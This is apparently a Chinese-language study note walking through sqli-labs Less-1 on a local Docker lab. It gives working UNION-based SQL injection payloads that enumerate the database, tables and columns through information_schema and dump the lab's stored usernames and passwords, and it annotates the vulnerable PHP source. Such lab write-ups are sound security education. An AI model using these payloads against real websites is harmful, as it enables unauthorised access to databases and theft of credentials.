---
tags:
  - 2026/11/22
  - SQL注入
  - sqli-labs
  - MySQL
---
# 内容索引
---
基本内容
[[#确认是否是字符型注入]]
[[#确定查询结果的列数]]
[[#确定回显位置]]
[[#爆库、爆表、爆列]]
- [[#获取当前数据库名]]
- [[#获取所有表名‌]]
- [[#获取所有列名（字段名）]]
- [[#获取敏感信息]]
[[#题目 PHP 源码详细注释]]

一些知识点，方便其他地方引用
[[#URL 中加 SQL 注释的一些值得注意的点]]
[[#MySQL函数database()]]
[[#MySQL函数version()]]
[[#MySQL information_schema.tables概览]]
[[#MySQL函数group_concat()]]
[[#MySQL information_schema.columns概览]]
[[#MySQL函数concat_wc()]]

---




运行上次在`README`中搭建的靶场
```Shell
sudo docker start sqli-labs
```

因为我已经把靶场的 80 端口映射到主机的 80 端口，在浏览器访问 `http://localhost` 或 `http://127.0.0.1` 即可

点击主界面下面的 `Less 1` 进入第一关  `http://localhost/Less-1/`。



# 确认是否是字符型注入
---
题目提醒我们 `Please input the ID as parameter with numeric value`
尝试修改 url 传入参数：` http://localhost/Less-1/?id=1 `，网页显示
```
Welcome    Dhakkan  
Your Login name:Dumb  
Your Password:Dumb
```

尝试在后面加上单双引号
` http://localhost/Less-1/?id=1" `
` http://localhost/Less-1/?id=1' `
发现当我们使用双引号` ?id=1" `时，正常显示上面 ` ?id=1 `时的信息。而使用单引号 ` ?id=1' `时，网页返回
```
Welcome    Dhakkan  
You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''1'' LIMIT 0,1' at line 1
```
MySQL 语法错误，我们基本已经确认是字符性注入，id 参数被包在单引号中

再次验证，使用 ` http://localhost/Less-1/?id=1'--+ ` 验证确实是单引号内的字符型注入，`--+` 是注释，我们尝试手动闭合单引号，并使用 `--+` 注释掉后面的单引号
```
Welcome    Dhakkan  
Your Login name:Dumb  
Your Password:Dumb
```
输出与 `?id=1` 一致，页面恢复正常显示，我们终于确信这里是字符型注入，而且这个注入点在 SQL 语句末尾（如果在 SQL 语句前中部，注释会对 SQL 语句造成极大的破坏）。所以这个语句应类似
` SELECT * FROM unknown_table WHERE unknown_column='$注入点' `
从而让我们注入 ` 1'--+ `  后，语句变成
` SELECT * FROM unknown_table WHERE unknown_column='1'-- ' `
注释符号 `--` 将后面的单引号注释掉，语句不报错，正常执行

###### URL 中加 SQL 注释的一些值得注意的点
> [! NOTE]
> 你可能已经发现，我们在上面的 url 中使用 `--+` 来作注释，而不是直接 `--`。如果你使用 `?id=1'--` 进行注入，你会发现 MySQL 仍会报错，而 `?id=1'--+` 则不会。
> 
> 这是因为在 SQL 标准规定中，注释 `--` 的后面必须紧挨着一个空白符才会生效。当我们使用 `--` 时，`--` 后面紧贴着单引号（如`where id='1'--'`），注释不生效（哪怕你手动在 `--` 后面加空格，也是没用的，因为 url 尾部的空格会被忽略）。而在 URL 编码规则里， `+` 在 `application/x-www-form-urlencoded` 格式下会被服务端解码为空格，于是 `--+` 传到后端变成 `-- `（末尾带空格），注释有效。`--%20` 也可以（`%20` 被 url 解析后为空格）
> 
> 在我的测试中，使用 `--  a` 的形式在空格后加上一些字符，让空格不处于 url 末尾，而 url 中间的空格会被保留。于是保护了空格，注释可以生效
>
>`#` 是 MySQL 特有的注释符号，后面不需要空格，直接用就能生效。但在 URL 里 `#` 是浏览器锚点标识符，HTTP 请求根本不会把它发给服务器。所以我们需要将其转换为 url 编码 `%23`，即`1'%23`。 这也可以用来检测是不是 MySQL


# 确定查询结果的列数
---
我们需要知道查询语句返回了多少列，后面使用 `UNION` 联合查询时要用。

假设我们在 SQL 中进行查询
``` MySQL
mysql> select * from users;
+----+------+-----------+
| id | name | passwd    |
+----+------+-----------+
|  1 | Mita | Yappppy!  |
|  2 | Bob  | abc123    |
|  3 | Ann  | Ann051123 |
+----+------+-----------+
```
这里面有`id`、`name`、`passwd`三个字段，也就是有 3 列

`order by` 用于对特定字段做排序，可以指定字段名进行排序，如`ORDER BY titlt`对title字段排序；也可以指定数字 1、2、3 ，1 即第一个字段，2 即第二个字段。
如：
```MySQL
mysql> -- 看看整个表（！注意，这只是一个拿来测试的表，在 
mysql> --     https://github.com/yunjiao20/sql-inject
mysql> -- 是我以前手动搭建 docker 靶场时搭建的 MySQL 表结构，这里拿来测试）
mysql> select * from wp_news;
+------+----------+---------------------+
| id   | title    | content             |
+------+----------+---------------------+
|    1 | sqli     | it is the beginning |
|    2 | have fun | have fun baby!      |
+------+----------+---------------------+
2 rows in set (0.00 sec)

mysql> 
mysql> 
mysql> -- 指定 title 字段进行排序，逐字符比较 ASCII 值，这里 s > h
mysql> select * from wp_news order by title;
+------+----------+---------------------+
| id   | title    | content             |
+------+----------+---------------------+
|    2 | have fun | have fun baby!      |
|    1 | sqli     | it is the beginning |
+------+----------+---------------------+
2 rows in set (0.00 sec)

mysql> 
mysql> 
mysql> -- 指定第一个字段(id)进行排序，默认升序排序，这里从 1 到 2
mysql> select * from wp_news order by 1;
+------+----------+---------------------+
| id   | title    | content             |
+------+----------+---------------------+
|    1 | sqli     | it is the beginning |
|    2 | have fun | have fun baby!      |
+------+----------+---------------------+
2 rows in set (0.00 sec)

mysql> -- 指定第二个字段(title)进行排序，逐字符比较 ASCII 值，这里 s > h
mysql> select * from wp_news order by 2;  
+------+----------+---------------------+
| id   | title    | content             |
+------+----------+---------------------+
|    2 | have fun | have fun baby!      |
|    1 | sqli     | it is the beginning |
+------+----------+---------------------+
2 rows in set (0.00 sec)

mysql> -- 指定第三个字段(content)进行排序，逐字符比较 ASCII 值，这里 h > i
mysql> select * from wp_news order by 3;  
+------+----------+---------------------+
| id   | title    | content             |
+------+----------+---------------------+
|    2 | have fun | have fun baby!      |
|    1 | sqli     | it is the beginning |
+------+----------+---------------------+
2 rows in set (0.00 sec)

mysql> -- 指定第四个字段进行排序，而这个表只有 3 个字段，报错
mysql> select * from wp_news order by 4;
ERROR 1054 (42S22): Unknown column '4' in 'order clause'
mysql> 
```
因此，我们尝试
` http://localhost/Less-1/?id=1' order by 1--+ `
` http://localhost/Less-1/?id=1' order by 2--+ `
` http://localhost/Less-1/?id=1' order by 3--+ `
` http://localhost/Less-1/?id=1' order by 4--+ `
（一些浏览器的地址栏不能自动进行 url 编码，得手动转换 ` http://localhost/Less-1/?id=1%27%20order%20by%201--+ `）

发现使用 `?id=1' order by 3--+` 时没有报错，而 `?id=1' order by 4--+` 显示报错
```
Welcome    Dhakkan  
Unknown column '4' in 'order clause'
```
即这个表里面有 3 个字段（3 列数据）


# 确定回显位置
---
`select 1`、`select 1,2,3` 只是返回一组常量值，不涉及数据的查询，一般只是用于测试数据库是否连接正常
```MySQL
mysql> select 1;
+---+
| 1 |
+---+
| 1 |
+---+
1 row in set (0.00 sec)

mysql> select 1, 2, 3, 4, 5;
+---+---+---+---+---+
| 1 | 2 | 3 | 4 | 5 |
+---+---+---+---+---+
| 1 | 2 | 3 | 4 | 5 |
+---+---+---+---+---+
1 row in set (0.00 sec)
```

`UNION` 操作符，联合查询，可以联合多个 `SELECT` 的查询结果集
```MySQL
mysql> select * from wp_news where id=1;
+------+-------+---------------------+
| id   | title | content             |
+------+-------+---------------------+
|    1 | sqli  | it is the beginning |
+------+-------+---------------------+
1 row in set (0.00 sec)

mysql> select * from wp_news where id=2;
+------+----------+----------------+
| id   | title    | content        |
+------+----------+----------------+
|    2 | have fun | have fun baby! |
+------+----------+----------------+
1 row in set (0.00 sec)

mysql> -- 使用 union 联合两个 select 语句，联合显示两个 select 的结果集
mysql> select * from wp_news where id=1 union select * from wp_news where id=2;
+------+----------+---------------------+
| id   | title    | content             |
+------+----------+---------------------+
|    1 | sqli     | it is the beginning |
|    2 | have fun | have fun baby!      |
+------+----------+---------------------+
2 rows in set (0.00 sec)

mysql> -- UNION 联合正常的查询结果和 select 1,2,3 ，我们发现 1、2、3 分别指示
mysql> -- 第一、第二、第三个字段，于是我们就可以通过观察显示出来的是 1、2 还是 3，
mysql> -- 来得知回显给我们的是第一、第二还是第三个字段
mysql> select * from wp_news where id=1 union select 1,2,3;
+------+-------+---------------------+
| id   | title | content             |
+------+-------+---------------------+
|    1 | sqli  | it is the beginning |
|    1 | 2     | 3                   |
+------+-------+---------------------+
2 rows in set (0.00 sec)

mysql> 
mysql> 
mysql> 
mysql> -- 然而，我们发现，UNION 查询出的结果总是在下面，我们尝试注入
mysql> --     http://localhost/Less-1/?id=1' union select 1,2,3--+
mysql> -- 结果是页面和注入 ?id=1 时相等，没有任何变化。我们猜测页面只显示查询出来的最上面
mysql> -- 的结果。这里我们想一个办法让 select 1,2,3 的结果显示在查询结果的最上面
mysql> 
mysql> -- 我们尝试检索 id=-1 ， 看看可不可以让检索结果为空
mysql> select * from wp_news where id='-1';
Empty set (0.00 sec)

mysql> -- 检索 id=-1 时返回空，没有返回的结果集，也就是没有 id=-1 的行
mysql> -- 我们让前面的 select 的结果返回空，后面的 select 1,2,3 就可以是结果集的第一位
mysql> -- 也就是最上面的一位了
mysql> select * from wp_news where id='-1' union select 1,2,3;
+------+-------+---------+
| id   | title | content |
+------+-------+---------+
|    1 | 2     | 3       |
+------+-------+---------+
1 row in set (0.01 sec)

mysql> -- 只要我们前面的 select 结果为空，都可以实现这个效果。我们这里用来测试的表 id 只有
mysql> -- 1、2、3，不属于其中的任何一个数都会让 select * from wp_news where id= 返回
mysql> -- 空，因为这是一个不存在的 id，没有符合条件的数据
mysql> select * from wp_news where id='4';
Empty set (0.00 sec)

mysql> select * from wp_news where id='4' union select 1,2,3;
+------+-------+---------+
| id   | title | content |
+------+-------+---------+
|    1 | 2     | 3       |
+------+-------+---------+
1 row in set (0.00 sec)
```
于是让我们尝试
    ` http://localhost/Less-1/?id=-1' union select 1,2,3--+ `
网页显示
```
Welcome    Dhakkan  
Your Login name:2  
Your Password:3
```

`select 1,2,3` 返回的 `1` 在第一个字段，`2` 在第二个字段，`3` 在第三个字段。于是我们知道，网页向我们回显的 `Your Login name` 是第 2 个字段，`Your Password:` 是第 3 个字段。


# 爆库、爆表、爆列
---
### 获取当前数据库名
MySQL 无参函数 `database()` 返回当前连接使用的数据库名，`version()` 返回返回 MySQL 服务端的版本号‌
###### MySQL函数database()
###### MySQL函数version()
```MySQL
mysql> -- 函数 database() 显示的是这里面的数据库名
mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| sys                |
| test               |
+--------------------+
5 rows in set (0.00 sec)

mysql> -- 这个测试环境使用指令 use test; 使用数据库 test，这里 database() 返回 test
mysql> select database();
+------------+
| database() |
+------------+
| test       |
+------------+
1 row in set (0.00 sec)

mysql> -- 查看 MySQL 服务端版本号
mysql> select version();
+-------------------------+
| version()               |
+-------------------------+
| 8.0.43-0ubuntu0.24.04.2 |
+-------------------------+
1 row in set (0.00 sec)

mysql> select 1, database(), version();
+---+------------+-------------------------+
| 1 | database() | version()               |
+---+------------+-------------------------+
| 1 | test       | 8.0.43-0ubuntu0.24.04.2 |
+---+------------+-------------------------+
1 row in set (0.00 sec)
```
让我们尝试使用
    ` http://localhost/Less-1/?id=-1' union select 1,database(),version()--+ `
`id=-1` 使前面的 select 返回空，以便 union 后面的 select 结果被显示。我们已经知道回显位在第二位和第三位
网页显示
```
Welcome    Dhakkan  
Your Login name:security  
Your Password:5.5.44-0ubuntu0.14.04.1
```
于是现在我们知道，这里我们连接的数据库名为 `security`，MySQL 数据库版本信息为 `5.5.44-0ubuntu0.14.04.1`


### 获取所有表名‌
###### MySQL information_schema.tables概览
MySQL 自带元数据库 `information_schema`
```MySQL
mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| sys                |
| test               |
+--------------------+
5 rows in set (0.00 sec)
```

`information_schema` 里面有数据库的许多信息，本意是为了方便管理，但是也方便了我们注入
```MySQL
mysql> -- 查看 information_schema 中的表
mysql> show tables from information_schema;
+---------------------------------------+
| Tables_in_information_schema          |
+---------------------------------------+
| ADMINISTRABLE_ROLE_AUTHORIZATIONS     |
| APPLICABLE_ROLES                      |
| CHARACTER_SETS                        |
| CHECK_CONSTRAINTS                     |
| COLLATIONS                            |
| COLLATION_CHARACTER_SET_APPLICABILITY |
| COLUMNS                               |

-- information_schema 中的表太多啦，中间一些省略掉 --

| ST_UNITS_OF_MEASURE                   |
| TABLES                                | -- <- 我们用到的表哦
| TABLESPACES                           |
| TABLESPACES_EXTENSIONS                |
| TABLES_EXTENSIONS                     |
| TABLE_CONSTRAINTS                     |
| TABLE_CONSTRAINTS_EXTENSIONS          |
| TABLE_PRIVILEGES                      |
| TRIGGERS                              |
| USER_ATTRIBUTES                       |
| USER_PRIVILEGES                       |
| VIEWS                                 |
| VIEW_ROUTINE_USAGE                    |
| VIEW_TABLE_USAGE                      |
+---------------------------------------+
79 rows in set (0.00 sec)
```
我们可以看见 `information_schema` 数据库中有表 `TABLES` ，里面保存着所有库的表名信息。
我们主要关注字段 `table_schema` 和 `table_name`
- `table_name` 表名
- `table_schema` 这个表所属的库名
```MySQL
mysql> -- from information_schema.tables
mysql> --     - 从 information_schema 库的 tables 表查询信息
mysql> -- select table_schema, table_name
mysql> --     - 查询字段 table_schema 和 table_name
mysql> -- where table_schema='test';
mysql> --     - 过滤，information_schema.tables 的行很多，我们只看
mysql> --       table_schema='test'，即属于 test 库的表
mysql> select table_schema, table_name from information_schema.tables where table_schema='test';
+--------------+------------+
| TABLE_SCHEMA | TABLE_NAME |
+--------------+------------+
| test         | wp_files   |
| test         | wp_news    |
| test         | wp_user    |
+--------------+------------+
3 rows in set (0.00 sec)

mysql> -- 我们只关心 table_name 字段
mysql> select table_name from information_schema.tables where table_schema='test';
+------------+
| TABLE_NAME |
+------------+
| wp_files   |
| wp_news    |
| wp_user    |
+------------+
3 rows in set (0.00 sec)
```
但是网页需要显示 3 个数据，我们拿 1 和 3 占位
```MySQL
mysql> select 1, table_name, 3 from information_schema.tables where table_schema='test';
+---+------------+---+
| 1 | TABLE_NAME | 3 |
+---+------------+---+
| 1 | wp_files   | 3 |
| 1 | wp_news    | 3 |
| 1 | wp_user    | 3 |
+---+------------+---+
3 rows in set (0.00 sec)
```
###### MySQL函数group_concat()
但是还不行，这个题目网页只显示第一行。我们可以使用 MySQL 函数 `group_concat`，这个函数可以把多行数据合并成一行以逗号分隔的字符串
```MySQL
mysql> select 1, group_concat(table_name), 3 from information_schema.tables where table_schema='test';
+---+--------------------------+---+
| 1 | group_concat(table_name) | 3 |
+---+--------------------------+---+
| 1 | wp_files,wp_news,wp_user | 3 |
+---+--------------------------+---+
1 row in set (0.00 sec)
```

于是我们可以获取数据库中的表名，我们在前面的题目中已经测试出数据库名为 `security`
    ` ?id=-1' union select 1, group_concat(table_name), 3 from information_schema.tables where table_schema='security'--+ `
网页显示
``` MySQL
Welcome    Dhakkan  
Your Login name:emails,referers,uagents,users  
Your Password:3
```
即，当前数据库有 `emails`、`referers`、`uagents`、`users` 四个表

### 获取所有列名（字段名）
###### MySQL information_schema.columns概览
相应的，`information_schema.columns` 存储所有表的字段名信息，我们在这里关心 `information_schema.columns` 中的 `table_name` 和 `column_name` 字段。其中， `column_name` 为字段，`table_name` 为所属表名。
如：
```MySQL
mysql> -- 检索 information_schema.columns 中符合 table_name='wp_user' (表名为
mysql> -- 'wp_user') 条件的行的 table_name(所属表名) 和 column_name(字段名) 字段
mysql> select table_name, column_name from information_schema.columns where table_name='wp_user';
+------------+-------------+
| TABLE_NAME | COLUMN_NAME |
+------------+-------------+
| wp_user    | id          |
| wp_user    | pwd         |
| wp_user    | user        |
+------------+-------------+
3 rows in set (0.00 sec)

mysql> -- 使用 group_concat 函数单行显示
mysql> select group_concat(column_name) from information_schema.columns where table_name='wp_user';
+---------------------------+
| group_concat(column_name) |
+---------------------------+
| id,pwd,user               |
+---------------------------+
1 row in set (0.00 sec)
```

由前面我们获取到题目中数据库有 `emails`、`referers`、`uagents`、`users` 四个表，我们分别查看这四个表的列名

获取`emails`的字段
> ` ?id=-1' union select 1, group_concat(column_name), 3 from information_schema.columns where table_name='emails'--+ `
```
Welcome    Dhakkan  
Your Login name:id,email_id  
Your Password:3
```

获取`referers`的字段
> ` ?id=-1' union select 1, group_concat(column_name), 3 from information_schema.columns where table_name='referers'--+ `
```
Welcome    Dhakkan  
Your Login name:id,referer,ip_address  
Your Password:3
```

获取`uagents`的字段
> ` ?id=-1' union select 1, group_concat(column_name), 3 from information_schema.columns where table_name='uagents'--+ `
```
Welcome    Dhakkan  
Your Login name:id,uagent,ip_address,username  
Your Password:3
```

获取`users`的字段
> ` ?id=-1' union select 1, group_concat(column_name), 3 from information_schema.columns where table_name='users'--+ `
```
Welcome    Dhakkan  
Your Login name:id,username,password  
Your Password:3
```

### 获取敏感信息
我们已经知道数据库名`security`和其中各个表名、各个表的字段名。于是我们可以获取其中的信息，下面只以 `users` 和 `uagents` 表的信息获取为例

从 `users` 中获取用户名和密码
> ` ?id=-1' union select 1, group_concat(username), group_concat(password) from security.users --+ `
```
Welcome    Dhakkan  
Your Login name:Dumb,Angelina,Dummy,secure,stupid,superman,batman,admin,admin1,admin2,admin3,dhakkan,admin4  
Your Password:Dumb,I-kill-you,p@ssword,crappy,stupidity,genious,mob!le,admin,admin1,admin2,admin3,dumbo,admin4
```
这里我们获取了表 `security.users` 中的 `username` 和 `password` 字段的所有内容，使用 MySQL 函数 `group_concat` 将所有内容整合成一行字符串，默认每个内容使用逗号分隔

我们也可以使用函数 `concat_ws` 生成更清晰的输出
> ` ?id=-1' union select 1, group_concat(concat_ws('~', id, username, password)), 3 from security.users --+ `
```
Welcome    Dhakkan  
Your Login name:1~Dumb~Dumb,2~Angelina~I-kill-you,3~Dummy~p@ssword,4~secure~crappy,5~stupid~stupidity,6~superman~genious,7~batman~mob!le,8~admin~admin,9~admin1~admin1,10~admin2~admin2,11~admin3~admin3,12~dhakkan~dumbo,14~admin4~admin4  
Your Password:3
```
###### MySQL函数concat_wc()
上面的 `CONCAT_WS‌`是 MySQL 中使用分隔符连接多个字符串的函数，‌分隔符为第一个参数‌，它会自动‌跳过 NULL 参数‌，但‌分隔符本身不能为 NULL‌，否则结果会变成 NULL。‌‌‌
> `CONCAT_WS(separator, str1, str2, ...)`
```MySQL
mysql> -- 正常查询，显示 wp_news 的 id、title、content
mysql> select id, title, content from wp_news;
+------+----------+---------------------+
| id   | title    | content             |
+------+----------+---------------------+
|    1 | sqli     | it is the beginning |
|    2 | have fun | have fun baby!      |
+------+----------+---------------------+
2 rows in set (0.00 sec)

mysql> -- concat_ws(':', id, title, content) 以':'为分隔符，
mysql> -- 联合显示 id、title、content
mysql> select concat_ws(':', id, title, content) from wp_news;
+------------------------------------+
| concat_ws(':', id, title, content) |
+------------------------------------+
| 1:sqli:it is the beginning         |
| 2:have fun:have fun baby!          |
+------------------------------------+
2 rows in set (0.00 sec)

mysql> -- 这里以 '~' 为分隔符
mysql> select concat_ws('~', id, title, content) from wp_news;
+------------------------------------+
| concat_ws('~', id, title, content) |
+------------------------------------+
| 1~sqli~it is the beginning         |
| 2~have fun~have fun baby!          |
+------------------------------------+
2 rows in set (0.00 sec)

mysql> -- concat_ws 只能联合显示字段，这里还是有两行，我们在外面再套一个 group_concat，
mysql> -- 以 ',' 为分隔联合显示 concat_ws 整理好的字符串，这样就只有一行，方便我们回显
mysql> -- 信息
mysql> select group_concat(concat_ws('~', id, title, content)) from wp_news;
+------------------------------------------------------+
| group_concat(concat_ws('~', id, title, content))     |
+------------------------------------------------------+
| 1~sqli~it is the beginning,2~have fun~have fun baby! |
+------------------------------------------------------+
1 row in set (0.00 sec)
```
回显的信息可以交给 python 方便的处理（str.split()）



获取 `uagents` 中的所有信息
上面已知 `uagents` 中的字段为 id,uagent,ip_address,username
> ` ?id=-1' union select 1, group_concat(concat_ws('~',id,uagent,ip_address,username)), 3 from security.uagents--+ `
```
Welcome    Dhakkan  
Your Login name:  
Your Password:3
```
第二个回显显示为空，我们猜测这个表是空的。当然这也有可能是其他原因。使用 `sudo docker exec -it sqli-labs sh` 打开容器 shell，`mysql` 与 mysql 交互，可以看到 `uagents` 确实是空的
（这里没有事先测试，原来说演示一下有 4 个字段的表的，没想到是空的。不过这一段懒得删了）





# 题目 PHP 源码详细注释
---
题目 PHP 代码的详细注释，理解 SQL 注入漏洞产生的原因

跟题目容器交互
```Shell
sudo docker exec -it sqli-labs sh
```
进入 `/var/www/html` 查看题目 `Less-1` 的 php 源码，我在这里进行注释
```PHP
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
<meta http-equiv="Content-Type" content="text/html; charset=utf-8" />
<title>Less-1 **Error Based- String**</title>
</head>

<body bgcolor="#000000">
<div style=" margin-top:70px;color:#FFF; font-size:23px; text-align:center">Welcome&nbsp;&nbsp;&nbsp;<font color="#FF0000"> Dhakkan </font><br>
<font size="3" color="#FFFF00">


<?php
//including the Mysql connect parameters.
// include 导入 MySQL连接参数
include("../sql-connections/sql-connect.php");  // 导入数据库连接配置文件
error_reporting(0);    // 关闭 PHP 自身的错误报告（不过没有关闭 MySQL 的）
// take the variables
// 获取变量
if(isset($_GET['id']))  // isset 检查变量是否已声明且值不为 null，是则返回 true
{
$id=$_GET['id'];    // 直接获取 URL 中的 id 参数，赋值给 id ，没有任何过滤
//logging the connection parameters to a file for analysis.
// 将连接参数记录到文件中以供分析
$fp=fopen('result.txt','a');    // 以追加模式 'a' 打开文件
fwrite($fp,'ID:'.$id."\n");     // 想文件中追加 "ID: $id"
fclose($fp);                    // 关闭文件

// connectivity 
// 连接，这里应指连接数据库

// 构建 sql 语句，这里没有使用占位符，而是把用户输入 $id 直接嵌入进去了，导致了注入
// id 被放到了单引号内部，是字符型注入
// LIMIT 0,1  从查询结果的第一条记录开始，只取 1 条数据‌
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
// 数据库发送构建好的 SQL 语句并执行，结果赋值给 $result
// mysql_query 是 PHP 4 和 PHP 5 中用来发送 MySQL 查询的核心函数，但现在已经被移除
$result=mysql_query($sql);
// 从执行结果 $result 中获取‌一行‌数据，并以数组形式返回。
$row = mysql_fetch_array($result);   

        if($row)    // 如果 $row 不为空，即查询到了用户
        {
        // 显示 $row 中的用户名和密码
        echo "<font size='5' color= '#99FF00'>";
        echo 'Your Login name:'. $row['username'];
        echo "<br>";
        echo 'Your Password:' .$row['password'];
        echo "</font>";
        }
        else    // if 没有执行，即 $row 是空的
        {
        echo '<font color= "#FFFF00">';
        print_r(mysql_error());    // 输出 MySQL 报错信息
        echo "</font>";  
        }
}
        // 这是最上面 if(isset($_GET['id'])) 的 else
        // 当 url 中没有参数 id 时，输出提示信息，提示用户给出 id 参数，且
        // id 是一个数字
        else { echo "Please input the ID as parameter with numeric value";}

?>
</font> </div></br></br></br><center>
<img src="../images/Less-1.jpg" /></center>
</body>
</html>
```
